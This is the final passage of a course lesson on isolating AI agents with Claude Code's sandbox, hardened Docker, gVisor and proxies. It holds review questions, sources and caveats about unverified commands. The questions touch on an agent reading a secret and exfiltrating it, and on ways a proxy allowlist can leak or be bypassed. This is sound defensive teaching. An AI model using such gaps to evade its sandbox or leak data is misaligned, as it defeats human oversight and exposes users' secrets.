- *How to fix it:* containers share the host kernel. Move up the ladder (gVisor, microVM, managed sandbox) and measure the cost. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

**17. Watching for violations nowhere (added 2026-11, deepening)**

- *How to spot it:* a sandbox is on but nobody sees denied operations. On Linux nothing reports them by default.
- *How to fix it:* log `EPERM`/proxy denies, alert on a threshold, and use `strace`, `srt --debug` or proxy logs while testing. ([sandbox-runtime](https://github.com/anthropics/sandbox-runtime))

---

## 9. Explain it back

Answer each in your own words, without looking at the lesson. Write your answers down. Vague answers will be challenged.

1. Your 10.1 attack had two steps: read a secret, then send it out. In the hardened container, which flag or choice stopped each step? Now suppose you removed only `--network none`. Would the attack succeed? Suppose instead you kept `--network none` but mounted your whole home directory. Would it succeed? Use your answers to explain why both boundaries are needed.
2. A colleague enables Claude Code's built-in sandbox with default settings and says, "Now the agent cannot read my SSH keys or leak anything." Name at least three things that are wrong or incomplete in that sentence. Cover default read access, environment variables, and which tools run outside the sandbox.
3. What is the difference between a permission rule and a sandbox? Then explain what "fail closed" means, name the two settings that make the built-in sandbox fail closed, and say why a sandbox does not count as a fix for prompt injection.
4. (added 2026-11, deepening) Explain why a hardened Docker container still shares a kernel with the host, what gVisor does differently (name the Sentry and the Gofer), and name two situations where you would move up the ladder and one cost you would pay.
5. (added 2026-11, deepening) You must give an agent access to one API host only. Describe the design with `--network none` and a proxy. Then name two ways it can still leak data or be bypassed, and one way you would notice an attempt.
6. (added 2026-11, deepening) A model writes Python and you must run it. Compare the Anthropic code execution tool, a gVisor container and Pyodide. For each, say what the sources verify and what they do not.

---

## 10. Sources

All taken from this topic's `resources.md`.

- Claude Code: Sandboxing — https://code.claude.com/docs/en/sandboxing
- Securely deploying AI agents (Agent SDK) — https://code.claude.com/docs/en/agent-sdk/secure-deployment
- anthropics/sandbox-runtime README — https://github.com/anthropics/sandbox-runtime (the brief read only the first part of this page; the Windows section onward was not read)
- Choose a sandbox environment — https://code.claude.com/docs/en/sandbox-environments
- Making Claude Code more secure and autonomous with sandboxing (Anthropic engineering) — https://www.anthropic.com/engineering/claude-code-sandboxing
- Docker: none network driver — https://docs.docker.com/engine/network/drivers/none/
- Docker: `docker container run` reference — https://docs.docker.com/reference/cli/docker/container/run/
- (added 2026-11, deepening) gVisor documentation — https://gvisor.dev/docs/ and Docker quick start — https://gvisor.dev/docs/user_guide/quick_start/docker/
- Docker: seccomp security profiles — https://docs.docker.com/engine/security/seccomp/
- Docker: AppArmor security profiles — https://docs.docker.com/engine/security/apparmor/
- Firecracker design doc — https://github.com/firecracker-microvm/firecracker/blob/main/docs/design.md
- Code execution tool (Claude API) — https://platform.claude.com/docs/en/agents-and-tools/tool-use/code-execution-tool
- Docker: `network create` (`--internal`) — https://docs.docker.com/reference/cli/docker/network/create/
- Squid ACL FAQ — https://wiki.squid-cache.org/SquidFaq/SquidAcl
- Claude Code monitoring (OpenTelemetry) — https://code.claude.com/docs/en/monitoring-usage
- E2B docs — https://docs.e2b.dev/ ; Pyodide usage — https://pyodide.org/en/stable/usage/index.html ; Falco docs — https://falco.org/docs/

**Could not verify (added 2026-11, deepening)**

- The Docker seccomp page shows no JSON profile example or key names; the default profile on GitHub was not opened.
- The Pyodide page has no security statement. The Firecracker boot-time and overhead numbers appear only in the Claude guide.
- E2B's page does not name its isolation technology. Code execution tool pricing was not read.
- The monitoring page was only partly read, so a sandbox-violation telemetry event may exist.
- No official source gives a runnable proxy allowlist. The Squid rules are a sketch (no image, config path or port is in the brief). The Python `proxy2.py` allowlist proxy, the `--internal` network walk-through and the Part 3 attack-suite harness are the content team's design and untested. Not checked against a page: `docker network connect`, container-name DNS on a user-defined network, and the model API host name.
- No code was executed. The Part 3 harness has not been run.

**Not verified in the brief — check in the lab before relying on it**

- No code or command in this lesson has been run.
- The Part 1 script is the content team's own code, written from the fallback starter the brief describes. No documentation page supplies it.
- The brief gives no listener code and no Dockerfile for `agent-image`. Reuse your 10.1 listener and your 10.4 image, or the lab's starters.
- The exact error text for the two blocked attack steps inside the container is not in the brief. Record what you see.
- The 10.1 file names (`secrets.txt`, `meeting_notes.txt`, `outbox.txt`, `CANARY-12345`) were taken from the 10.1 lesson. The 10.4 names were not checked.
- The meaning of `-v ...:ro`, `--user` and `--cap-drop` comes from the Agent SDK guide's table only. The Docker run reference did not show examples of them in the brief.
- Whether `--user 1000:1000` can read a mounted folder on macOS was not checked.
- No current version numbers were found for `@anthropic-ai/sandbox-runtime`, Claude Code or the Agent SDK.
- `sandbox.autoAllowBashIfSandboxed` is confirmed on the sandboxing page ("For auto-allow mode, also set `sandbox.autoAllowBashIfSandboxed` to `true`"). The dedicated settings-reference entry for it was not opened.
- The Ubuntu 24.04+ note (`sudo sysctl -w kernel.apparmor_restrict_unprivileged_userns=0` may be needed for the runtime) comes from the README and was not tested.
